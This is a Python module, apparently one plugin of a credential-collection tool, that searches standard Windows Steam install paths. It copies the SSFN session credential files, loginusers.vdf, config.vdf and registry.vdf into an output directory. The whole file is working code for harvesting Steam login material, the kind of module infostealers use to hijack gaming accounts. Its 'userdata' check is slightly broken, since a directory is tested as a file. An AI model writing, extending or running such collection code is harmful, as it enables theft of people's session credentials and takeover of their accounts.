"""Steam session files (SSFN credentials + account metadata)."""

from pathlib import Path

from .util import PROGRAMDATA, copy_file, copy_tree, log

STEAM_DIRS = [
    Path("C:/Program Files (x86)/Steam"),
    Path("C:/Program Files/Steam"),
    PROGRAMDATA / "Steam",
]


def extract(out_dir: Path):
    for steam in STEAM_DIRS:
        if not (steam / "config").is_dir():
            continue
        dest = out_dir / "Steam"
        total = 0
        for ssfn in steam.glob("ssfn*"):
            total += copy_file(ssfn, dest / ssfn.name)
        total += copy_tree(
            steam / "config", dest / "config",
            include=["loginusers.vdf", "config.vdf"], max_bytes=2 * 1024 * 1024,
        )
        for registry in (steam / "registry.vdf", steam / "userdata"):
            if registry.is_file():
                total += copy_file(registry, dest / registry.name)
        if total:
            log.info("steam: %d bytes", total)
            return total
    return 0
